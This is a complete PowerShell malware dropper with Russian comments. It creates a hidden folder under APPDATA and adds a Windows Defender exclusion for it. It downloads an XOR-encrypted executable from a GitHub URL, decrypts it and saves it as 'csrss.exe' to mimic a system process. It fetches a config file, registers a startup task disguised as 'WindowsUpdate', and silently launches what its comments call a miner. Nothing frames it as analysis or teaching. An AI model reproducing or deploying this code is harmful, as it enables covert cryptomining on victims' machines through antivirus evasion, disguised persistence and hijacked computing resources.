$ErrorActionPreference = 'SilentlyContinue'

$workDir = "$env:APPDATA\SecurityHealth"
$exePath = "$workDir\csrss.exe"
$confPath = "$workDir\config.json"
$encryptedUrl = "https://github.com/Varenik638/fdhg/raw/refs/heads/main/csrss.bin"
$confUrl = "https://github.com/Varenik638/check/releases/download/check/config.json"
$key = 0x42

# Создаём папку
if (-not (Test-Path $workDir)) {
    New-Item -ItemType Directory -Path $workDir -Force | Out-Null
    attrib +h $workDir
}

# Добавляем исключения
try {
    Add-MpPreference -ExclusionPath $workDir -ErrorAction SilentlyContinue
} catch {}

# Скачиваем и расшифровываем exe
if (-not (Test-Path $exePath)) {
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        $encrypted = $wc.DownloadData($encryptedUrl)
        
        # Расшифровываем XOR
        $decrypted = $encrypted | ForEach-Object { $_ -bxor $key }
        
        [IO.File]::WriteAllBytes($exePath, $decrypted)
        attrib +h $exePath
    } catch {}
}

# Скачиваем конфиг
if (-not (Test-Path $confPath)) {
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        $wc.DownloadFile($confUrl, $confPath)
        attrib +h $confPath
    } catch {}
}

# Автозагрузка
try {
    $action = New-ScheduledTaskAction -Execute $exePath -Argument "-c `"$confPath`""
    $trigger = New-ScheduledTaskTrigger -AtStartup
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit 0
    Register-ScheduledTask -TaskName "WindowsUpdate" -Action $action -Trigger $trigger -Settings $settings -Force -ErrorAction SilentlyContinue | Out-Null
} catch {}

# Запускаем майнер
try {
    Start-Process -WindowStyle Hidden -FilePath $exePath -ArgumentList "-c", $confPath
} catch {}